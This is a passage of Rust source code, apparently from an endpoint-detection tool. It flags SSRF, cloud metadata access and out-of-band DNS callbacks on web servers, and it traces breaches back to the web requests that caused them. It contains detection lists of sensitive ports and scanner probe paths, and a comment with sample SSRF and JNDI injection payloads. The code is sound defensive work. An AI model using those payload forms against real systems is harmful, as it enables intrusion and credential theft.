fn is_imds_target(target_lower: &str) -> bool {
    let trimmed = target_lower.trim_end_matches('.');
    IMDS_TARGETS.iter().any(|t| trimmed == *t)
}

fn is_sensitive_ssrf_port(port: u16) -> bool {
    matches!(port, 389 | 636 | 1099 | 1389 | 2375 | 2376 | 6379 | 8500 | 9200 | 10250)
}

fn label_shannon_entropy(label: &str) -> f64 {
    if label.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 128];
    let mut total = 0u32;
    for b in label.bytes() {
        if (b as usize) < 128 {
            counts[b as usize] += 1;
            total += 1;
        }
    }
    if total == 0 {
        return 0.0;
    }
    let n = total as f64;
    let mut h = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / n;
            h -= p * p.log2();
        }
    }
    h
}

/// Detect strange OOB DNS callbacks (OAST/Collaborator/canary/rare high-entropy external domains),
/// cloud IMDS SSRF (`169.254.169.254`), and novel JNDI/internal-service SSRF on a web server,
/// even when ZERO shell processes (`1007`) are spawned!
pub fn analyze_web_ssrf_callbacks(
    host: &str,
    dns_events: &[EdrDnsQueryEvent],
    outbound_net: &[EdrOutboundNetEvent],
    inferred_vhosts: Vec<String>,
) -> EdrProcessChainAnalysis {
    let host_lower = host.trim().to_ascii_lowercase();
    let mut trigger_points: Vec<ShellSpawnPoint> = Vec::new();
    let mut callback_targets: BTreeSet<String> = BTreeSet::new();
    let mut chain_steps: Vec<ProcessChainStep> = Vec::new();
    let mut web_worker: Option<String> = None;
    let mut high_risk = false;

    let mut next_synthetic_pid = 90_000u32;

    // 1. Inspect DNS queries (`4003`) for OAST/canary/IMDS/rare high-entropy callback domains.
    let mut sorted_dns: Vec<&EdrDnsQueryEvent> = dns_events
        .iter()
        .filter(|d| d.host.trim().eq_ignore_ascii_case(&host_lower))
        .collect();
    sorted_dns.sort_by_key(|d| d.event_time_ms);

    for d in sorted_dns {
        let q = d.query_hostname.trim().trim_end_matches('.').to_ascii_lowercase();
        if q.is_empty() {
            continue;
        }
        let known_oast = is_known_oast_domain(&q);
        let is_imds_dns = is_imds_target(&q);
        let leftmost = q.split('.').next().unwrap_or("");
        let high_ent_label = leftmost.len() >= 10 && label_shannon_entropy(leftmost) >= 3.3;
        let fleet_rare = d.fleet_prevalence_hosts.is_some_and(|c| c <= 2);

        // Suspicious if:
        // - Known OAST/Collaborator/Canary/Webhook/Tunnel service (even if single hit!), OR
        // - Novel IMDS hostname (`metadata.google.internal`) on a web host, OR
        // - Novel to this host AND (fleet-rare AND high-entropy leftmost OOB exfil/token label)!
        let suspicious = known_oast
            || (is_imds_dns && d.is_novel_domain)
            || (d.is_novel_domain && fleet_rare && high_ent_label);
        if !suspicious {
            continue;
        }

        if known_oast || is_imds_dns {
            high_risk = true;
        }
        let pname = normalize_proc_basename(&d.process_name);
        if web_worker.is_none() && !pname.is_empty() {
            web_worker = Some(pname.clone());
        }
        callback_targets.insert(q.clone());
        next_synthetic_pid += 1;
        trigger_points.push(ShellSpawnPoint {
            shell_pid: next_synthetic_pid,
            shell_name: format!("dns:{q}"),
            web_worker_name: if pname.is_empty() {
                "web_server".to_string()
            } else {
                pname.clone()
            },
            event_time_ms: d.event_time_ms,
        });
        if chain_steps.len() < MAX_FRONT_DOOR_PROCESS_CHAIN {
            chain_steps.push(ProcessChainStep {
                parent: if pname.is_empty() {
                    "web_server".to_string()
                } else {
                    pname
                },
                process: format!("dns_callback:{q}"),
                user: String::new(),
                event_time_ms: d.event_time_ms,
            });
        }
    }

    // 2. Inspect outbound network connections (`4001`) for novel IMDS SSRF, JNDI/LDAP, or internal-service SSRF.
    let mut sorted_net: Vec<&EdrOutboundNetEvent> = outbound_net
        .iter()
        .filter(|n| n.host.trim().eq_ignore_ascii_case(&host_lower))
        .collect();
    sorted_net.sort_by_key(|n| n.event_time_ms);

    for n in sorted_net {
        let dip = n.dst_ip.trim().to_ascii_lowercase();
        if dip.is_empty() || !n.is_novel {
            continue;
        }
        let pname = normalize_proc_basename(&n.process_name);
        let is_imds = is_imds_target(&dip);
        let is_jndi_or_internal = is_sensitive_ssrf_port(n.dst_port);
        let from_web_worker = pname.is_empty()
            || is_web_worker_process(&pname, "", "")
            || matches!(pname.as_str(), "curl" | "wget" | "python" | "python3");

        if !(from_web_worker && (is_imds || is_jndi_or_internal)) {
            continue;
        }
        high_risk = true;
        if web_worker.is_none() && !pname.is_empty() {
            web_worker = Some(pname.clone());
        }
        callback_targets.insert(dip.clone());
        next_synthetic_pid += 1;
        trigger_points.push(ShellSpawnPoint {
            shell_pid: n.pid.unwrap_or(next_synthetic_pid),
            shell_name: format!("ssrf:{dip}:{}", n.dst_port),
            web_worker_name: if pname.is_empty() {
                "web_server".to_string()
            } else {
                pname.clone()
            },
            event_time_ms: n.event_time_ms,
        });
        if chain_steps.len() < MAX_FRONT_DOOR_PROCESS_CHAIN {
            chain_steps.push(ProcessChainStep {
                parent: if pname.is_empty() {
                    "web_server".to_string()
                } else {
                    pname
                },
                process: format!("ssrf_egress:{dip}:{}", n.dst_port),
                user: String::new(),
                event_time_ms: n.event_time_ms,
            });
        }
    }

    trigger_points.sort_by_key(|t| (t.event_time_ms, t.shell_pid));
    let kind = if !trigger_points.is_empty() {
        EdrBreachKind::SsrfOobCallback
    } else {
        EdrBreachKind::BenignEnterpriseNoise
    };

    EdrProcessChainAnalysis {
        kind,
        web_worker_name: web_worker,
        shell_spawns: trigger_points,
        recon_commands: Vec::new(),
        high_risk_payload: high_risk,
        process_chain: chain_steps,
        cmdline_public_ips: Vec::new(),
        inferred_vhosts,
        callback_targets: callback_targets.into_iter().take(8).collect(),
    }
}

fn is_commodity_scanner_decoy_path(path: &str) -> bool {
    let p = path.trim().to_ascii_lowercase();
    matches!(
        p.as_str(),
        "/.env"
            | "/.git/config"
            | "/.git/head"
            | "/wp-login.php"
            | "/wp-admin"
            | "/xmlrpc.php"
            | "/actuator/env"
            | "/actuator/health"
            | "/phpmyadmin"
            | "/phpmyadmin/"
            | "/robots.txt"
            | "/favicon.ico"
            | "/cgi-bin/luci"
    ) || p.starts_with("/.well-known/")
        || p.starts_with("/.git/")
}

/// The edge blocked the request, so it never reached the server.
fn is_edge_blocked(w: &WebFrontDoorEvent) -> bool {
    w.disposition_id == 2
}

/// Statuses that usually mean scanner noise. The server picks the status, so a webshell can answer
/// 404 to every command: such a request still counts when there is direct evidence against it.
fn is_error_status(code: u16) -> bool {
    matches!(code, 403 | 404 | 429 | 451)
}

/// The request URL carries the address the server then called back to.
fn echoes_callback_target(w: &WebFrontDoorEvent, targets: &[String]) -> bool {
    if targets.is_empty() {
        return false;
    }
    let url_and_q = format!(
        "{} {}",
        w.path.to_ascii_lowercase(),
        w.query_string.to_ascii_lowercase()
    );
    targets.iter().any(|t| {
        !t.is_empty()
            && (url_and_q.contains(t.as_str())
                || t.split('.')
                    .next()
                    .is_some_and(|lbl| lbl.len() >= 8 && url_and_q.contains(lbl)))
    })
}

/// Stricter form of [`echoes_callback_target`]: the whole address, not only its first label. A
/// label such as `metadata` also appears in ordinary URLs.
fn names_full_callback_target(w: &WebFrontDoorEvent, targets: &[String]) -> bool {
    let path = w.path.to_ascii_lowercase();
    let query = w.query_string.to_ascii_lowercase();
    targets
        .iter()
        .any(|t| !t.is_empty() && (path.contains(t.as_str()) || query.contains(t.as_str())))
}

fn compute_lag_stddev_ms(lags: &[i64]) -> f64 {
    if lags.len() < 2 {
        return 0.0;
    }
    let n = lags.len() as f64;
    let mean = lags.iter().map(|&v| v as f64).sum::<f64>() / n;
    let var = lags
        .iter()
        .map(|&v| {
            let d = (v as f64) - mean;
            d * d
        })
        .sum::<f64>()
        / n;
    var.sqrt()
}

/// Maximum tight causal lag (ms) required for Tier-1 LB attribution without an exact trace ID.
const MAX_TIER1_TIGHT_LB_LAG_MS: i64 = 2_000;

/// Execute 3-tier reverse front-door attribution from a confirmed backend EDR process chain back
/// to the causing Cloudflare/Akamai/WAF web request(s).
///
/// Hard-mode first: works with **ZERO LB logs, ZERO trace IDs, and ZERO CMDB** while refusing to
/// blame unrelated scanners on non-web breaches or genuinely ambiguous single-shot zero-days.
pub fn attribute_web_front_door(
    host: &str,
    chain: &EdrProcessChainAnalysis,
    web_events: &[WebFrontDoorEvent],
    lb_events: &[LbHopEvent],
    outbound_net: &[EdrOutboundNetEvent],
) -> FrontDoorAttribution {
    let scanners_filtered = web_events
        .iter()
        .filter(|w| is_edge_blocked(w) || is_error_status(w.status_code))
        .count() as u32;

    // Tier 3A: Non-web breach (SSH/WMI/cron) or benign noise -> strictly abstain!
    if !matches!(
        chain.kind,
        EdrBreachKind::WebWorkerRce | EdrBreachKind::SsrfOobCallback
    ) || chain.shell_spawns.is_empty()
    {
        return FrontDoorAttribution {
            status: FrontDoorStatus::NonWebOrigin,
            tier: FrontDoorTier::None,
            confidence: 0.0,
            vhost: None,
            method: None,
            route: None,
            web_worker: chain.web_worker_name.clone(),
            attacker_ips: Vec::new(),
            trigger_event_uids: Vec::new(),
            trigger_sources: Vec::new(),
            process_chain: chain.process_chain.clone(),
            scanners_filtered,
            candidate_count: 0,
            ambiguous_candidates: Vec::new(),
            evidence_summary: format!(
                "Backend process lineage is non-web ({}); abstained from web front-door attribution ({scanners_filtered} CDN scanner probes ignored).",
                match chain.kind {
                    EdrBreachKind::NonWebBreach => "non-web host intrusion",
                    EdrBreachKind::BenignEnterpriseNoise => "benign enterprise activity",
                    EdrBreachKind::WebWorkerRce => "web_worker_rce",
                    EdrBreachKind::SsrfOobCallback => "ssrf_oob_callback",
                }
            ),
        };
    }

    let host_lower = host.trim().to_ascii_lowercase();
    let spawn_times: Vec<i64> = chain.shell_spawns.iter().map(|s| s.event_time_ms).collect();
    let t0_spawn = spawn_times[0];

    // Addresses the breached host called out to. An exact address counts near any spawn, since a
    // webshell may call back only on a later command. The weaker /24 and ASN hints stay tied to the
    // first spawn.
    const C2_WINDOW_MS: i64 = 15_000;
    let mut sorted_spawns = spawn_times.clone();
    sorted_spawns.sort_unstable();
    let near_any_spawn = |ts: i64| {
        let next = sorted_spawns.partition_point(|&st| st < ts.saturating_sub(C2_WINDOW_MS));
        sorted_spawns
            .get(next)
            .is_some_and(|&st| st <= ts.saturating_add(C2_WINDOW_MS))
    };
    let mut c2_ips: HashSet<String> = chain.cmdline_public_ips.iter().cloned().collect();
    let mut c2_p24s: HashSet<String> = c2_ips.iter().filter_map(|ip| ipv4_prefix24(ip)).collect();
    let mut c2_asns: HashSet<u32> = HashSet::new();

    for ne in outbound_net {
        if ne.host.trim().eq_ignore_ascii_case(&host_lower) && near_any_spawn(ne.event_time_ms) {
            if !ne.dst_ip.trim().is_empty() {
                c2_ips.insert(ne.dst_ip.clone());
            }
            if ne.event_time_ms.abs_diff(t0_spawn) > C2_WINDOW_MS as u64 {
                continue;
            }
            if !ne.dst_ip.trim().is_empty() {
                if let Some(p24) = ipv4_prefix24(&ne.dst_ip) {
                    c2_p24s.insert(p24);
                }
            }
            if let Some(asn) = ne.dst_asn {
                if asn > 0 {
                    c2_asns.insert(asn);
                }
            }
        }
    }

    // Requests that reached the server (shared by Tier-1 corroboration and Tier-2). An error
    // response counts only with direct evidence: the request names, or comes from, an address the
    // server called out to. Timing, duration or route alone would blame scanners and broken links.
    let non_blocked: Vec<&WebFrontDoorEvent> = web_events
        .iter()
        .filter(|w| {
            !is_edge_blocked(w)
                && (!is_error_status(w.status_code)
                    || c2_ips.contains(&w.client_ip)
                    || names_full_callback_target(w, &chain.callback_targets))
        })
        .collect();
    let scanners_filtered = (web_events.len() - non_blocked.len()) as u32;

    // ── TIER 1: Opportunistic Exact LB upstream_host + Trace-ID / Tight IP+Vhost Join ────
    let mut matching_lbs: Vec<&LbHopEvent> = lb_events
        .iter()
        .filter(|lb| {
            lb.upstream_host.trim().eq_ignore_ascii_case(&host_lower)
                && !is_error_status(lb.status_code)
                && {
                    let lag = t0_spawn - lb.event_time_ms;
                    (-MAX_EDGE_CLOCK_SKEW_MS..=MAX_LB_CAUSAL_LAG_MS).contains(&lag)
                }
        })
        .collect();
    matching_lbs.sort_by_key(|lb| (t0_spawn - lb.event_time_ms).abs());

    // 1A. Exact trace/request-ID join across matching LB hops -> highest confidence (0.99).
    for &lb in &matching_lbs {
        let Some(ref tid) = lb.trace_id else {
            continue;
        };
        let tid_trimmed = tid.trim();
        if tid_trimmed.is_empty() {
            continue;
        }
        if let Some(cdn) = non_blocked.iter().copied().find(|w| {
            w.trace_id
                .as_deref()
                .is_some_and(|wt| wt.trim().eq_ignore_ascii_case(tid_trimmed))
        }) {
            let mut sources = BTreeSet::new();
            sources.insert(cdn.source_type.clone());
            sources.insert(lb.source_type.clone());
            return FrontDoorAttribution {
                status: FrontDoorStatus::Attributed,
                tier: FrontDoorTier::ExactTraceOrLb,
                confidence: 0.99,
                vhost: Some(cdn.vhost.clone()),
                method: Some(cdn.method.clone()),
                route: Some(cdn.path.clone()),
                web_worker: chain.web_worker_name.clone(),
                attacker_ips: vec![cdn.client_ip.clone()],
                trigger_event_uids: vec![cdn.event_uid.clone()],
                trigger_sources: sources.into_iter().take(MAX_FRONT_DOOR_SOURCES).collect(),
                process_chain: chain.process_chain.clone(),
                scanners_filtered,
                candidate_count: 1,
                ambiguous_candidates: Vec::new(),
                evidence_summary: format!(
                    "Tier-1 exact trace/LB join on upstream_host={} ({}ms lag; {} CDN scanner probes filtered).",
                    host,
                    t0_spawn - cdn.event_time_ms,
                    scanners_filtered
                ),
            };
        }
    }

    // 1B. Without a trace ID, award `0.96` ONLY when there is a single unambiguous tight-lag
    //     (`<= 2s`) LB hop with non-empty XFF IP + vhost corroborated by either an exact
    //     `(client_ip, vhost, lag <= 2s)` edge web event OR (when no CDN logs exist) a matching
    //     `inferred_vhosts` hint. Busy/loose LB hops fall through to Tier-2 or downgrade to
    //     `Ambiguous` instead of blaming the nearest innocent LB row!
    let tight_lbs: Vec<&LbHopEvent> = matching_lbs
        .iter()
        .copied()
        .filter(|lb| {
            let lag = t0_spawn - lb.event_time_ms;
            (-MAX_EDGE_CLOCK_SKEW_MS..=MAX_TIER1_TIGHT_LB_LAG_MS).contains(&lag)
                && !lb.xff_ip.trim().is_empty()
                && !lb.vhost.trim().is_empty()
        })
        .collect();
    let distinct_tight_keys: BTreeSet<(String, String, String)> = tight_lbs
        .iter()
        .map(|lb| {
            (
                lb.xff_ip.trim().to_ascii_lowercase(),
                lb.vhost.trim().to_ascii_lowercase(),
                lb.path.trim().to_ascii_lowercase(),
            )
        })
        .collect();

    if distinct_tight_keys.len() == 1 {
        if let Some(&best_lb) = tight_lbs.first() {
            let lb_ip = best_lb.xff_ip.trim();
            let lb_vhost = best_lb.vhost.trim();
            let corroborated_cdn = non_blocked.iter().copied().find(|w| {
                let web_lag = t0_spawn - w.event_time_ms;
                let hop_delta = (best_lb.event_time_ms - w.event_time_ms).abs();
                w.client_ip.trim().eq_ignore_ascii_case(lb_ip)
                    && w.vhost.trim().eq_ignore_ascii_case(lb_vhost)
                    && (-MAX_EDGE_CLOCK_SKEW_MS..=MAX_TIER1_TIGHT_LB_LAG_MS).contains(&web_lag)
                    && hop_delta <= MAX_TIER1_TIGHT_LB_LAG_MS
            });
            let corroborated_hint_only = non_blocked.is_empty()
                && !chain.inferred_vhosts.is_empty()
                && vhost_matches_hint(&lb_vhost.to_ascii_lowercase(), &chain.inferred_vhosts);

            if let Some(cdn) = corroborated_cdn {
                let mut sources = BTreeSet::new();
                sources.insert(cdn.source_type.clone());
                sources.insert(best_lb.source_type.clone());
                return FrontDoorAttribution {
                    status: FrontDoorStatus::Attributed,
                    tier: FrontDoorTier::ExactTraceOrLb,
                    confidence: 0.96,
                    vhost: Some(best_lb.vhost.clone()),
                    method: Some(best_lb.method.clone()),
                    route: Some(best_lb.path.clone()),
                    web_worker: chain.web_worker_name.clone(),
                    attacker_ips: vec![best_lb.xff_ip.clone()],
                    trigger_event_uids: vec![cdn.event_uid.clone()],
                    trigger_sources: sources.into_iter().take(MAX_FRONT_DOOR_SOURCES).collect(),
                    process_chain: chain.process_chain.clone(),
                    scanners_filtered,
                    candidate_count: 1,
                    ambiguous_candidates: Vec::new(),
                    evidence_summary: format!(
                        "Tier-1 LB upstream_host={} exact IP+vhost tight-lag join ({}ms lag; {} CDN scanner probes filtered).",
                        host,
                        t0_spawn - best_lb.event_time_ms,
                        scanners_filtered
                    ),
                };
            } else if corroborated_hint_only {
                return FrontDoorAttribution {
                    status: FrontDoorStatus::Attributed,
                    tier: FrontDoorTier::ExactTraceOrLb,
                    confidence: 0.96,
                    vhost: Some(best_lb.vhost.clone()),
                    method: Some(best_lb.method.clone()),
                    route: Some(best_lb.path.clone()),
                    web_worker: chain.web_worker_name.clone(),
                    attacker_ips: vec![best_lb.xff_ip.clone()],
                    trigger_event_uids: Vec::new(),
                    trigger_sources: vec![best_lb.source_type.clone()],
                    process_chain: chain.process_chain.clone(),
                    scanners_filtered,
                    candidate_count: 1,
                    ambiguous_candidates: Vec::new(),
                    evidence_summary: format!(
                        "Tier-1 LB upstream_host={} unique tight-lag X-Forwarded-For + vhost hint join ({}ms lag).",
                        host,
                        t0_spawn - best_lb.event_time_ms,
                    ),
                };
            }
        }
    }

    // ── TIER 2A: HARD MODE — Multi-Command Time-Series Phase-Lock Cross-Correlation ──
    if spawn_times.len() >= 2 {
        // Pass 1: Phase-lock grouped by external `client_ip`.
        let mut by_ip: HashMap<&str, Vec<&WebFrontDoorEvent>> = HashMap::new();
        for &w in &non_blocked {
            by_ip.entry(w.client_ip.as_str()).or_default().push(w);
        }

        struct IpScore<'a> {
            score: f64,
            matched_spawns: usize,
            lag_stddev: f64,
            mean_lag: i64,
            ip: &'a str,
            matched_evts: Vec<&'a WebFrontDoorEvent>,
        }

        let mut ip_scores: Vec<IpScore<'_>> = Vec::new();
        for (ip, evts) in &by_ip {
            let mut matched_evts: Vec<&WebFrontDoorEvent> = Vec::new();
            let mut lags: Vec<i64> = Vec::new();
            let mut extra = 0.0f64;

            for &st in &spawn_times {
                let best = evts
                    .iter()
                    .copied()
                    .filter(|w| {
                        let lag = st - w.event_time_ms;
                        (-MAX_EDGE_CLOCK_SKEW_MS..=MAX_WEBSHELL_CAUSAL_LAG_MS).contains(&lag)
                    })
                    .min_by_key(|w| (st - w.event_time_ms).abs());
                if let Some(w) = best {
                    let lag = st - w.event_time_ms;
                    lags.push(lag);
                    matched_evts.push(w);
                    if matches!(w.method.as_str(), "POST" | "PUT" | "PATCH") {
                        extra += 1.0;
                    }
                    if !w.route_admitted {
                        extra += 1.5;
                    }
                    if w.duration_ms.unwrap_or(0) >= 120 {
                        extra += 0.5;
                    }
                    if vhost_matches_hint(&w.vhost.to_ascii_lowercase(), &chain.inferred_vhosts) {
                        extra += 0.75;
                    }
                }
            }
            let matched_n = matched_evts.len();
            let ratio = matched_n as f64 / spawn_times.len() as f64;
            if matched_n >= 2 && ratio >= 0.60 {
                let stddev = compute_lag_stddev_ms(&lags);
                let consistency_bonus = if stddev <= 300.0 {
                    2.0
                } else if stddev <= 600.0 {
                    1.0
                } else {
                    0.0
                };
                let mean_lag = lags.iter().sum::<i64>() / (matched_n as i64);
                let total_score = (matched_n as f64) * 5.0 + consistency_bonus + extra;
                ip_scores.push(IpScore {
                    score: total_score,
                    matched_spawns: matched_n,
                    lag_stddev: stddev,
                    mean_lag,
                    ip,
                    matched_evts,
                });
            }
        }
        ip_scores.sort_by(|a, b| b.score.total_cmp(&a.score));

        if let Some(top) = ip_scores.first() {
            let runner = ip_scores.get(1).map(|r| r.score).unwrap_or(0.0);
            if top.score - runner >= 2.5 {
                let first_ev = top.matched_evts[0];
                let sources: Vec<String> = top
                    .matched_evts
                    .iter()
                    .map(|w| w.source_type.clone())
                    .collect::<BTreeSet<_>>()
                    .into_iter()
                    .take(MAX_FRONT_DOOR_SOURCES)
                    .collect();
                let uids: Vec<String> = top
                    .matched_evts
                    .iter()
                    .map(|w| w.event_uid.clone())
                    .take(MAX_FRONT_DOOR_EVENT_UIDS)
                    .collect();
                let conf = (0.84 + 0.03 * (top.matched_spawns.min(4) as f64)).min(0.97);
                return FrontDoorAttribution {
                    status: FrontDoorStatus::Attributed,
                    tier: FrontDoorTier::TimeseriesPhaseLockIp,
                    confidence: (conf * 100.0).round() / 100.0,
                    vhost: Some(first_ev.vhost.clone()),
                    method: Some(first_ev.method.clone()),
                    route: Some(first_ev.path.clone()),
                    web_worker: chain.web_worker_name.clone(),
                    attacker_ips: vec![top.ip.to_string()],
                    trigger_event_uids: uids,
                    trigger_sources: sources,
                    process_chain: chain.process_chain.clone(),
                    scanners_filtered,
                    candidate_count: ip_scores.len() as u32,
                    ambiguous_candidates: Vec::new(),
                    evidence_summary: format!(
                        "Hard-mode time-series phase-lock: {}/{} {} matched {} {} (mean lag {}ms, σ={:.0}ms; {} CDN scanner probes rejected).",
                        top.matched_spawns,
                        spawn_times.len(),
                        if chain.kind == EdrBreachKind::SsrfOobCallback {
                            "SSRF/OOB callbacks"
                        } else {
                            "web-worker shell spawns"
                        },
                        first_ev.method,
                        first_ev.path,
                        top.mean_lag,
                        top.lag_stddev,
                        scanners_filtered
                    ),
                };
            }
        }

        // Pass 2: Rotating-Residential-IP Webshell Fallback — phase-lock grouped by `(vhost, method, path)`.
        let mut by_route: HashMap<(String, String, String), Vec<&WebFrontDoorEvent>> =
            HashMap::new();
        for &w in &non_blocked {
            // Skip plain admitted GET pages so normal browsing doesn't masquerade as a webshell route
            if w.route_admitted && w.method.eq_ignore_ascii_case("GET") {
                continue;
            }
            by_route
                .entry((
                    w.vhost.to_ascii_lowercase(),
                    w.method.to_ascii_uppercase(),
                    w.path.to_ascii_lowercase(),
                ))
                .or_default()
                .push(w);
        }

        struct RouteScore<'a> {
            score: f64,
            matched_spawns: usize,
            lag_stddev: f64,
            mean_lag: i64,
            matched_evts: Vec<&'a WebFrontDoorEvent>,
        }

        let mut route_scores: Vec<RouteScore<'_>> = Vec::new();
        for ((vhost_l, meth_u, _path_l), evts) in &by_route {
            let mut matched_evts: Vec<&WebFrontDoorEvent> = Vec::new();
            let mut lags: Vec<i64> = Vec::new();
            for &st in &spawn_times {
                let best = evts
                    .iter()
                    .copied()
                    .filter(|w| {
                        let lag = st - w.event_time_ms;
                        (-MAX_EDGE_CLOCK_SKEW_MS..=MAX_WEBSHELL_CAUSAL_LAG_MS).contains(&lag)
                    })
                    .min_by_key(|w| (st - w.event_time_ms).abs());
                if let Some(w) = best {
                    lags.push(st - w.event_time_ms);
                    matched_evts.push(w);
                }
            }
            let matched_n = matched_evts.len();
            let ratio = matched_n as f64 / spawn_times.len() as f64;
            if matched_n >= 2 && ratio >= 0.60 {
                let stddev = compute_lag_stddev_ms(&lags);
                let mean_lag = lags.iter().sum::<i64>() / (matched_n as i64);
                let first = matched_evts[0];
                let mut sc = (matched_n as f64) * 5.0
                    + if !first.route_admitted { 2.0 } else { 0.5 }
                    + if matches!(meth_u.as_str(), "POST" | "PUT" | "PATCH") {
                        1.5
                    } else {
                        0.0
                    }
                    + if stddev <= 300.0 { 2.0 } else { 0.0 };
                if vhost_matches_hint(vhost_l, &chain.inferred_vhosts) {
                    sc += 1.5;
                }
                route_scores.push(RouteScore {
                    score: sc,
                    matched_spawns: matched_n,
                    lag_stddev: stddev,
                    mean_lag,
                    matched_evts,
                });
            }
        }
        route_scores.sort_by(|a, b| b.score.total_cmp(&a.score));

        if let Some(top) = route_scores.first() {
            let runner = route_scores.get(1).map(|r| r.score).unwrap_or(0.0);
            if top.score - runner >= 2.5 {
                let first_ev = top.matched_evts[0];
                let ips: Vec<String> = top
                    .matched_evts
                    .iter()
                    .map(|w| w.client_ip.clone())
                    .collect::<BTreeSet<_>>()
                    .into_iter()
                    .take(MAX_FRONT_DOOR_IPS)
                    .collect();
                let sources: Vec<String> = top
                    .matched_evts
                    .iter()
                    .map(|w| w.source_type.clone())
                    .collect::<BTreeSet<_>>()
                    .into_iter()
                    .take(MAX_FRONT_DOOR_SOURCES)
                    .collect();
                let uids: Vec<String> = top
                    .matched_evts
                    .iter()
                    .map(|w| w.event_uid.clone())
                    .take(MAX_FRONT_DOOR_EVENT_UIDS)
                    .collect();
                return FrontDoorAttribution {
                    status: FrontDoorStatus::Attributed,
                    tier: FrontDoorTier::TimeseriesPhaseLockRoute,
                    confidence: 0.91,
                    vhost: Some(first_ev.vhost.clone()),
                    method: Some(first_ev.method.clone()),
                    route: Some(first_ev.path.clone()),
                    web_worker: chain.web_worker_name.clone(),
                    attacker_ips: ips.clone(),
                    trigger_event_uids: uids,
                    trigger_sources: sources,
                    process_chain: chain.process_chain.clone(),
                    scanners_filtered,
                    candidate_count: route_scores.len() as u32,
                    ambiguous_candidates: Vec::new(),
                    evidence_summary: format!(
                        "Hard-mode rotating-IP route phase-lock: {}/{} {} matched {} {} across {} client IP(s) (mean lag {}ms, σ={:.0}ms; {} scanner probes rejected).",
                        top.matched_spawns,
                        spawn_times.len(),
                        if chain.kind == EdrBreachKind::SsrfOobCallback {
                            "SSRF/OOB callbacks"
                        } else {
                            "shell spawns"
                        },
                        first_ev.method,
                        first_ev.path,
                        ips.len(),
                        top.mean_lag,
                        top.lag_stddev,
                        scanners_filtered
                    ),
                };
            }
        }
    }

    // ── TIER 2B: HARD MODE — Single-Shot RCE -> Persistent Reverse Shell Causal Scorer ──
    struct SingleShotCand<'a> {
        score: f64,
        lag: i64,
        has_strong_anchor: bool,
        reasons: Vec<&'static str>,
        ev: &'a WebFrontDoorEvent,
    }

    let mut cands: Vec<SingleShotCand<'_>> = Vec::new();
    for &w in &non_blocked {
        let lag = t0_spawn - w.event_time_ms;
        if !(-MAX_EDGE_CLOCK_SKEW_MS..=MAX_SINGLE_SHOT_CAUSAL_LAG_MS).contains(&lag) {
            continue;
        }
        let mut sc = 0.0f64;
        let mut has_strong_anchor = false;
        let mut reasons: Vec<&'static str> = Vec::new();

        // 0. Direct SSRF / OAST callback target echo in CDN URL or query string!
        // E.g. `?url=http://169.254.169.254/...` or `?q=${jndi:ldap://k9m2.oast.pro/a}`
        if echoes_callback_target(w, &chain.callback_targets) {
            sc += 12.0;
            has_strong_anchor = true;
            reasons.push("ssrf_callback_echo_in_url");
        }

        // 1. Outbound 4001 / cmdline C2 IP / /24 / ASN correlation
        let p24 = ipv4_prefix24(&w.client_ip);
        if c2_ips.contains(&w.client_ip) {
            sc += 10.0;
            has_strong_anchor = true;
            reasons.push("exact_c2_ip_match");
        } else if p24.as_ref().is_some_and(|p| c2_p24s.contains(p)) {
            sc += 6.5;
            has_strong_anchor = true;
            reasons.push("c2_subnet24_match");
        } else if w.client_asn.is_some_and(|a| c2_asns.contains(&a)) {
            sc += 5.0;
            has_strong_anchor = true;
            reasons.push("c2_asn_match");
        }

        // 2. Elevated HTTP execution duration / TTFB
        let dur = w.duration_ms.unwrap_or(0);
        if dur >= 1_000 {
            sc += 4.0;
            has_strong_anchor = true;
            reasons.push("elevated_http_duration");
        } else if dur >= 400 {
            sc += 1.5;
            reasons.push("moderate_http_duration");
        }

        // 3. Unadmitted / novel route or query-param tampering
        // A fast (<400ms) commodity scanner probe (`/.env`, `/.git/config`, `/wp-login.php`) that
        // hits a 200-OK SPA catch-all without query params or C2 overlap is NOT a strong causal
        // anchor on its own.
        if !w.route_admitted {
            sc += 2.5;
            if !is_commodity_scanner_decoy_path(&w.path)
                && (!w.query_string.trim().is_empty() || dur >= 400)
            {
                has_strong_anchor = true;
            }
            reasons.push("novel_route");
        }
        if !w.query_string.trim().is_empty() {
            sc += 1.5;
            reasons.push("query_params");
        }

        // 4. Write/exec HTTP verb
        if matches!(w.method.as_str(), "POST" | "PUT" | "PATCH") {
            sc += 1.5;
            reasons.push("write_method");
        }

        // 5. Tight causal lag (within 800ms before shell spawn)
        if (-MAX_EDGE_CLOCK_SKEW_MS..=800).contains(&lag) {
            sc += 1.5;
            reasons.push("tight_causal_lag");
        }

        // 6. Soft zero-CMDB vhost hint bonus
        if vhost_matches_hint(&w.vhost.to_ascii_lowercase(), &chain.inferred_vhosts) {
            sc += 1.5;
            reasons.push("vhost_hint_match");
        }

        // 7. Low BotScore
        if w.bot_score.is_some_and(|b| b <= 25) {
            sc += 1.0;
            reasons.push("low_bot_score");
        }

        if sc > 0.0 {
            cands.push(SingleShotCand {
                score: sc,
                lag,
                has_strong_anchor,
                reasons,
                ev: w,
            });
        }
    }
    cands.sort_by(|a, b| b.score.total_cmp(&a.score));

    if let Some(top) = cands.first() {
        let runner = cands.get(1).map(|r| r.score).unwrap_or(0.0);
        // Require at least one strong causal anchor (C2 IP/ASN, URL callback echo, >=1s execution
        // stall, or novel unadmitted route) so busy admitted routes like `POST /login` never blame
        // an innocent user on weak circumstantial timing/bot-score ties alone.
        if top.has_strong_anchor && top.score >= 7.0 && (top.score - runner) >= 2.0 {
            let conf = (0.72 + ((top.score - 7.0) * 0.025)).clamp(0.72, 0.94);
            return FrontDoorAttribution {
                status: FrontDoorStatus::Attributed,
                tier: FrontDoorTier::SingleShotCausal,
                confidence: (conf * 100.0).round() / 100.0,
                vhost: Some(top.ev.vhost.clone()),
                method: Some(top.ev.method.clone()),
                route: Some(top.ev.path.clone()),
                web_worker: chain.web_worker_name.clone(),
                attacker_ips: vec![top.ev.client_ip.clone()],
                trigger_event_uids: vec![top.ev.event_uid.clone()],
                trigger_sources: vec![top.ev.source_type.clone()],
                process_chain: chain.process_chain.clone(),
                scanners_filtered,
                candidate_count: cands.len() as u32,
                ambiguous_candidates: Vec::new(),
                evidence_summary: format!(
                    "Hard-mode single-shot causal attribution: {} {} ({}ms prior, score {:.1} vs runner-up {:.1}; signals: {}; {} scanner probes rejected).",
                    top.ev.method,
                    top.ev.path,
                    top.lag,
                    top.score,
                    runner,
